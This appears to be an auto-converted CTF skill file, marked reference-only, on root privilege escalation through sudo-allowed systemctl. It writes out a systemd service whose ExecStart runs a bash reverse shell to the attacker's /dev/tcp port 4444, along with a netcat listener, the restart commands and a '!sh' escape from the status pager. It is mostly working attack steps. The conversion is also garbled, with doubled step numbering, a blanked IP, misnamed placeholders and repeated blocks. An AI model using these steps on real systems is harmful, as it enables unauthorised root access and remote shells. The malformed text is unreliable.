---
id: challenge-sudo-systemctl-privilege-escalation-4aa173
name: sudo systemctl privilege escalation
description: If we can run "systemctl" command as root, and we can edit the config file, then we might be a root user.
category: pwn
triggers: [sudo systemctl privilege escalation, general, unknown, sudo, systemctl, privilege, escalation]
tools: [netcat, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-081d98aa94f3
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo systemctl privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-081d98aa94f3.json` (`TECH-5CFF600044A64A09`)
**Source validation:** `imported`

## When to use

- sudo systemctl privilege escalation
- general
- Unknown

## Steps

### 1. Modify Configurations

If we can run "systemctl" command as root, and we can edit the config file, then we might be a root user.

```bash
sudo -l

(ALL) NOPASSWD: systemctl
```

### 2. 1. Update the Config File

We need to insert the payload for reverse shell to get a root shell into the /etc/systemd/system/example.service. Replace “\” with your local ip address.

**Expected:** [Unit] This is an example service. [Service] Type=simple User=root ExecStart=/bin/bash -c 'bash -i >& /dev/tcp//4444 0>&1' [Install] WantedBy=multi-user.target

### 3. 2. Start Listener in Local Machine

Then start listener for getting a root shell.

```bash
nc -lvnp 4444
```

### 4. 3. Restart the Service

Reload the daemon and restart. Now we should get a shell in local machine.

```bash
sudo systemctl daemon-reload
sudo systemctl restart example.service
```

### 5. Spawn Shell in the Pager

If we can execute systemctl status as root, we can spawn another shell in the pager. Just run the command with sudo. Then enter the following command in the pager like less. Spawning the shell, then we can get another user shell.

```bash
sudo -l

# output
(ALL) NOPASSWD: systemctl status example.service
```

### 6. Spawn Shell in the Pager (command 2)

If we can execute systemctl status as root, we can spawn another shell in the pager. Just run the command with sudo. Then enter the following command in the pager like less. Spawning the shell, then we can get another user shell.

```bash
sudo systemctl status example.service
```

### 7. Spawn Shell in the Pager (command 3)

If we can execute systemctl status as root, we can spawn another shell in the pager. Just run the command with sudo. Then enter the following command in the pager like less. Spawning the shell, then we can get another user shell.

```bash
!sh
```

## Placeholders to review

`ALL`, `NOPASSWD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
